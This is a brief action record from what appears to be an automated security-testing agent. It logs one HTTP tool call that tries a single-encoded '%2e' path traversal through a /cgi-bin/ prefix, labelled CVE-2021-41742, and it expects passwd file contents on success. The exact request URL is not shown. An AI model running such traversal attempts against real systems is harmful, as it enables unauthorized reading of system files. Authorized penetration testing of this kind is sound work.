# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with passwd content or 403/404/400 negative result for CVE-2021-41742 single-encoded %2e via /cgi-bin/ prefix","directly_call_identifier":"cgi_bin_single_encode_traversal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10},"next_movements":[{"id":"icons_single_400_neg","op":"done"}]}
```

